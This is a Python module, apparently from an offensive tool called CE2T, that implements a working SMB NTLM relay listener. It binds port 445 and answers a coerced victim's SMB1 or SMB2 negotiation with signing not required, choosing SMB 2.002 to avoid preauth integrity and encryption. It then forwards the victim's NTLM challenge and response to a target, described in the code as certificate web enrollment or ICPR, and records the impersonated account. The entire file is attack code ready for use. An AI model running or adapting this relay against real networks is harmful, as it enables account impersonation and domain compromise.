from __future__ import annotations

import secrets
import socket
import struct
import time
from dataclasses import dataclass
from typing import Protocol

from impacket import nt_errors, ntlm
from impacket import smb3structs as smb2
from impacket.spnego import SPNEGO_NegTokenInit, SPNEGO_NegTokenResp, TypesMech

from ce2t.exceptions import ConfigurationError, TransportError

SMB_PORT = 445
# NetBIOS session service: one zero byte then a 24-bit length.
HEADER = 4
MAX_MESSAGE = 65536
SMB2_HEADER = 64
# Offsets from the start of the SMB2 header to each response's security buffer.
NEGOTIATE_BUFFER_OFFSET = 0x80
SESSION_BUFFER_OFFSET = 0x48
NTLMSSP = b"NTLMSSP\0"
NTLM_NEGOTIATE = b"\x01\0\0\0"
NTLM_AUTHENTICATE = b"\x03\0\0\0"
# Message-type byte (offset 8) to its name, for naming the one a victim actually sent.
NTLM_MESSAGE_TYPES = {1: "NEGOTIATE", 2: "CHALLENGE", 3: "AUTHENTICATE"}
# SPNEGO wrappers: a GSS-API InitialContextToken, or a bare NegTokenResp.
ASN1_APPLICATION_CONSTRUCTED = 0x60
ASN1_NEG_TOKEN_RESP = 0xA1
ACCEPT_INCOMPLETE = b"\x01"
MECH_NTLMSSP = TypesMech["NTLMSSP - Microsoft NTLM Security Support Provider"]
SMB1_MAGIC = b"\xffSMB"
# Offset of the command byte in an SMB1 header, and SMB_COM_NEGOTIATE.
SMB1_COMMAND = 4
SMB1_NEGOTIATE = 0x72
# Dialect strings a client lists in a multi-protocol negotiate to announce SMB2 support.
SMB2_DIALECT_STRINGS = (b"SMB 2.???\x00", b"SMB 2.002\x00")
# 100ns intervals between 1601-01-01 and the Unix epoch.
FILETIME_EPOCH = 116444736000000000
# A victim may restart NTLM after a challenge instead of completing it (seen with mseven/
# MS-EVEN). Each restart is honoured with a fresh challenge; this caps a victim that keeps
# restarting without ever authenticating, so one connection cannot spin forever.
MAX_HANDSHAKE_RESTARTS = 5


@dataclass(frozen=True, slots=True)
class RelayedIdentity:
    """The account the victim authenticated as, read from its NTLM AUTHENTICATE."""

    domain: str
    username: str
    workstation: str = ""

    def __str__(self) -> str:
        return f"{self.domain}\\{self.username}" if self.domain else self.username


class RelayTarget(Protocol):
    """What the listener forwards to; the web enrollment and ICPR connections satisfy it."""

    def challenge(self, negotiate_message: bytes) -> bytes: ...

    def complete(self, authenticate_message: bytes) -> None: ...


class SmbRelayListener:
    """Binds an SMB port and relays the first complete authentication it receives."""

    def __init__(
        self,
        *,
        port: int = SMB_PORT,
        address: str = "0.0.0.0",  # noqa: S104 - a victim connects from outside
        smb2: bool = True,
    ) -> None:
        self._port = port
        self._address = address
        # Whether a client's SMB1 multi-protocol negotiate may be answered in SMB2.
        self._smb2 = smb2
        self._socket: socket.socket | None = None

    def bind(self) -> tuple[str, int]:
        """Bind and listen, so coercion is only triggered once a victim can be received."""
        listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            listener.bind((self._address, self._port))
            listener.listen(1)
        except PermissionError as exc:
            listener.close()
            raise ConfigurationError(
                f"Binding port {self._port} requires root. Run CE2T with the privilege or "
                "choose a PORT above 1023 and coerce the victim to that port"
            ) from exc
        except OSError as exc:
            listener.close()
            raise ConfigurationError(
                f"Port {self._port} cannot be bound ({exc.strerror}). A local SMB service "
                "may already hold it"
            ) from exc
        self._socket = listener
        host, port = listener.getsockname()
        return str(host), int(port)

    def serve_once(self, target: RelayTarget, *, timeout: float) -> RelayedIdentity:
        """Relay one victim's authentication, or raise when none completes in time."""
        listener = self._socket
        if listener is None:
            raise TransportError("The relay listener was not bound")
        deadline = time.monotonic() + timeout
        listener.settimeout(timeout)
        try:
            connection, _ = listener.accept()
        except TimeoutError as exc:
            raise TransportError(
                f"No authentication reached the relay within {timeout:.0f} seconds"
            ) from exc
        with connection:
            return self._exchange(connection, target, deadline)

    def close(self) -> None:
        if self._socket is not None:
            self._socket.close()
            self._socket = None

    def _exchange(
        self, connection: socket.socket, target: RelayTarget, deadline: float
    ) -> RelayedIdentity:
        negotiated = False
        challenged = False
        session_id = 0
        restarts = 0
        while True:
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                raise TransportError("The victim's authentication did not complete in time")
            connection.settimeout(remaining)
            message = _receive(connection)
            if message.startswith(SMB1_MAGIC):
                if not self._smb2:
                    raise TransportError(
                        "The victim opened with SMB1 and SMB2 support is switched off, so "
                        "the connection was not moved to SMB2. Relaying over SMB1 is not "
                        "implemented; switch SMB2 support on to relay this client"
                    )
                # A current Windows client still opens this way; answering in SMB2 moves
                # the connection over before the authentication starts.
                _send(connection, _multi_protocol_response(message))
                negotiated = True
                continue
            packet = smb2.SMB2Packet(message)
            command = packet["Command"]
            if command == smb2.SMB2_NEGOTIATE:
                _send(connection, _negotiate_response(packet))
                negotiated = True
                continue
            if command != smb2.SMB2_SESSION_SETUP:
                _send(connection, _error_response(packet, nt_errors.STATUS_NOT_SUPPORTED))
                continue
            if not negotiated:
                raise TransportError("The victim sent a session setup before negotiating")
            token = _security_blob(packet)
            if not challenged:
                challenge = target.challenge(_negotiate_message(token))
                session_id = _new_session_id()
                _send(connection, _challenge_response(packet, challenge, session_id))
                challenged = True
                continue
            # Already challenged. A victim that restarts NTLM sends a fresh NEGOTIATE here
            # rather than the AUTHENTICATE, which mseven (MS-EVEN) does intermittently. The
            # authentication is spent once, so honour the restart with a new challenge
            # instead of abandoning it; NTLM binds each challenge to its NEGOTIATE, so the
            # target is asked for a fresh one.
            restart = _restart_negotiate(token)
            if restart is not None:
                restarts += 1
                if restarts > MAX_HANDSHAKE_RESTARTS:
                    raise TransportError(
                        "The victim kept restarting the NTLM handshake without completing it"
                    )
                challenge = target.challenge(restart)
                session_id = _new_session_id()
                _send(connection, _challenge_response(packet, challenge, session_id))
                continue
            authenticate = _authenticate_message(token)
            identity = _identity(authenticate)
            target.complete(authenticate)
            # The victim's part is over; a logon failure stops it cleanly.
            _send(connection, _error_response(packet, nt_errors.STATUS_LOGON_FAILURE, session_id))
            return identity


def _receive(connection: socket.socket) -> bytes:
    header = _read_exactly(connection, HEADER)
    length = struct.unpack(">I", header)[0] & 0x00FFFFFF
    if not 0 < length <= MAX_MESSAGE:
        raise TransportError(f"The victim announced an unusable message length of {length}")
    return _read_exactly(connection, length)


def _read_exactly(connection: socket.socket, length: int) -> bytes:
    data = b""
    while len(data) < length:
        try:
            chunk = connection.recv(length - len(data))
        except TimeoutError as exc:
            raise TransportError("The victim stopped responding mid-authentication") from exc
        if not chunk:
            raise TransportError("The victim closed the connection mid-authentication")
        data += chunk
    return data


def _send(connection: socket.socket, message: bytes) -> None:
    connection.sendall(struct.pack(">I", len(message) & 0x00FFFFFF) + message)


def _response(
    packet: smb2.SMB2Packet, status: int, session_id: int | None = None
) -> smb2.SMB2Packet:
    response = smb2.SMB2Packet()
    response["Flags"] = smb2.SMB2_FLAGS_SERVER_TO_REDIR
    response["Status"] = status
    response["CreditRequestResponse"] = 1
    response["Command"] = packet["Command"]
    response["MessageID"] = packet["MessageID"]
    # The server assigns the session at the challenge and both session-setup responses
    # carry it; other responses just echo the request's id.
    response["SessionID"] = packet["SessionID"] if session_id is None else session_id
    response["TreeID"] = 0
    return response


def _error_response(packet: smb2.SMB2Packet, status: int, session_id: int | None = None) -> bytes:
    response = _response(packet, status, session_id)
    # An SMB2 error response carries a nine-byte body with an empty variable part.
    response["Data"] = struct.pack("<HHI", 9, 0, 0) + b"\0"
    return bytes(response.getData())


def _new_session_id() -> int:
    """A non-zero SMB2 session id the client continues on; a real client rejects session 0."""
    return secrets.randbits(63) + 1


def _multi_protocol_response(message: bytes) -> bytes:
    """Answer an SMB1 multi-protocol negotiate in SMB2 (MS-SMB2 3.2.4.2.1, 3.3.5.3.1).

    Windows opens a connection with a legacy SMB1 negotiate that lists SMB2 dialects, so
    an SMB1 first packet does not mean an SMB1-only client. The reply is an SMB2 negotiate
    response with message id 0, after which the client continues in SMB2. Only a client
    offering no SMB2 dialect at all cannot be relayed.
    """
    if len(message) <= SMB1_COMMAND or message[SMB1_COMMAND] != SMB1_NEGOTIATE:
        raise TransportError(
            "The victim sent an SMB1 command other than a negotiation, which this relay "
            "does not implement"
        )
    if not any(dialect in message for dialect in SMB2_DIALECT_STRINGS):
        raise TransportError(
            "The victim's negotiation offers no SMB2 dialect, so it cannot be relayed"
        )
    # SMB 2.002 keeps the client out of SMB3 preauth integrity and encryption, neither of
    # which a relayed authentication can satisfy.
    return _negotiate_data(message_id=0, dialect=smb2.SMB2_DIALECT_002)


def _negotiate_response(packet: smb2.SMB2Packet) -> bytes:
    """Answer with SMB 2.1 and signing enabled but not required, so NTLM can be relayed."""
    return _negotiate_data(int(packet["MessageID"]), smb2.SMB2_DIALECT_21)


def _negotiate_data(message_id: int, dialect: int) -> bytes:
    body = smb2.SMB2Negotiate_Response()
    body["SecurityMode"] = smb2.SMB2_NEGOTIATE_SIGNING_ENABLED
    body["DialectRevision"] = dialect
    body["ServerGuid"] = b"CE2TRELAYCE2TREL"
    body["Capabilities"] = 0
    body["MaxTransactSize"] = MAX_MESSAGE
    body["MaxReadSize"] = MAX_MESSAGE
    body["MaxWriteSize"] = MAX_MESSAGE
    now = _filetime()
    body["SystemTime"] = now
    body["ServerStartTime"] = now
    body["SecurityBufferOffset"] = NEGOTIATE_BUFFER_OFFSET
    blob = SPNEGO_NegTokenInit()
    blob["MechTypes"] = [MECH_NTLMSSP]
    body["Buffer"] = blob.getData()
    body["SecurityBufferLength"] = len(body["Buffer"])
    response = smb2.SMB2Packet()
    response["Flags"] = smb2.SMB2_FLAGS_SERVER_TO_REDIR
    response["Status"] = nt_errors.STATUS_SUCCESS
    response["CreditRequestResponse"] = 1
    response["Command"] = smb2.SMB2_NEGOTIATE
    response["MessageID"] = message_id
    response["SessionID"] = 0
    response["TreeID"] = 0
    response["Data"] = body
    return bytes(response.getData())


def _challenge_response(packet: smb2.SMB2Packet, challenge: bytes, session_id: int) -> bytes:
    """Hand the target's challenge back unchanged, asking the victim to continue.

    The response carries the server-assigned, non-zero SessionID. A real SMB2 client
    refuses to continue an authentication on session 0 and restarts the NTLM handshake
    (MS-SMB2 3.3.5.5.3), which would strand the relay on a fresh NEGOTIATE.
    """
    token = SPNEGO_NegTokenResp()
    token["NegState"] = ACCEPT_INCOMPLETE
    token["SupportedMech"] = MECH_NTLMSSP
    token["ResponseToken"] = challenge
    body = smb2.SMB2SessionSetup_Response()
    body["SecurityBufferOffset"] = SESSION_BUFFER_OFFSET
    body["Buffer"] = token.getData()
    body["SecurityBufferLength"] = len(body["Buffer"])
    response = _response(packet, nt_errors.STATUS_MORE_PROCESSING_REQUIRED, session_id)
    response["Data"] = body
    return bytes(response.getData())


def _security_blob(packet: smb2.SMB2Packet) -> bytes:
    body = smb2.SMB2SessionSetup(packet["Data"])
    offset = body["SecurityBufferOffset"] - SMB2_HEADER
    length = body["SecurityBufferLength"]
    blob = bytes(packet["Data"])[offset : offset + length]
    if not blob:
        raise TransportError("The victim's session setup carried no authentication token")
    return blob


def _negotiate_message(blob: bytes) -> bytes:
    """The NTLM NEGOTIATE, whether SPNEGO-wrapped or sent raw."""
    if blob.startswith(NTLMSSP):
        return _checked(blob, NTLM_NEGOTIATE, "NEGOTIATE")
    if blob[0] == ASN1_APPLICATION_CONSTRUCTED:
        return _checked(
            _unwrap(blob, SPNEGO_NegTokenInit, "MechToken"), NTLM_NEGOTIATE, "NEGOTIATE"
        )
    raise TransportError("The victim's first token is not an NTLM negotiation")


def _authenticate_message(blob: bytes) -> bytes:
    """The NTLM AUTHENTICATE, whether SPNEGO-wrapped or sent raw."""
    if blob.startswith(NTLMSSP):
        return _checked(blob, NTLM_AUTHENTICATE, "AUTHENTICATE")
    if blob[0] == ASN1_NEG_TOKEN_RESP:
        return _checked(
            _unwrap(blob, SPNEGO_NegTokenResp, "ResponseToken"), NTLM_AUTHENTICATE, "AUTHENTICATE"
        )
    raise TransportError("The victim's second token is not an NTLM authentication")


def _restart_negotiate(token: bytes) -> bytes | None:
    """The fresh NTLM NEGOTIATE a post-challenge token restarts with, else None.
    """
    try:
        if token.startswith(NTLMSSP):
            message = token
        elif token[:1] == bytes([ASN1_APPLICATION_CONSTRUCTED]):
            message = bytes(SPNEGO_NegTokenInit(token)["MechToken"])
        elif token[:1] == bytes([ASN1_NEG_TOKEN_RESP]):
            message = bytes(SPNEGO_NegTokenResp(token)["ResponseToken"])
        else:
            return None
    except Exception:  # noqa: BLE001 - impacket parses SPNEGO by raising; treat as not a restart
        return None
    if message.startswith(NTLMSSP) and message[8:12] == NTLM_NEGOTIATE:
        return message
    return None


def _unwrap(blob: bytes, structure: type, field: str) -> bytes:
    """Read one token out of an untrusted SPNEGO blob, which impacket parses by exception."""
    try:
        return bytes(structure(blob)[field])
    except Exception as exc:  # noqa: BLE001 - impacket raises bare Exception and KeyError
        raise TransportError(
            f"The victim's SPNEGO token could not be read ({type(exc).__name__})"
        ) from exc


def _ntlm_message_type(message: bytes) -> str:
    """Name the NTLMSSP message at offset 8, so a mismatch says what actually arrived."""
    if len(message) < 12:
        return "a truncated NTLM message"
    code = struct.unpack("<I", message[8:12])[0]
    return f"NTLM {NTLM_MESSAGE_TYPES[code]}" if code in NTLM_MESSAGE_TYPES else f"NTLM type {code}"


def _checked(message: bytes, kind: bytes, name: str) -> bytes:
    if not message.startswith(NTLMSSP):
        raise TransportError(f"The victim's token is not an NTLM {name} message")
    if message[8:12] != kind:
        raise TransportError(
            f"The victim sent {_ntlm_message_type(message)} where an NTLM {name} was expected"
        )
    return message


def _identity(authenticate: bytes) -> RelayedIdentity:
    """Read the claimed account from the AUTHENTICATE; the target decides whether it holds."""
    response = ntlm.NTLMAuthChallengeResponse()
    try:
        response.fromString(authenticate)
        return RelayedIdentity(
            domain=_utf16(response["domain_name"]),
            username=_utf16(response["user_name"]),
            workstation=_utf16(response["host_name"]),
        )
    except Exception as exc:  # noqa: BLE001 - impacket raises bare exceptions here
        raise TransportError(
            f"The victim's authentication could not be read ({type(exc).__name__})"
        ) from exc


def _utf16(value: bytes) -> str:
    return bytes(value).decode("utf-16le", "replace")


def _filetime() -> int:
    return FILETIME_EPOCH + int(time.time() * 10_000_000)
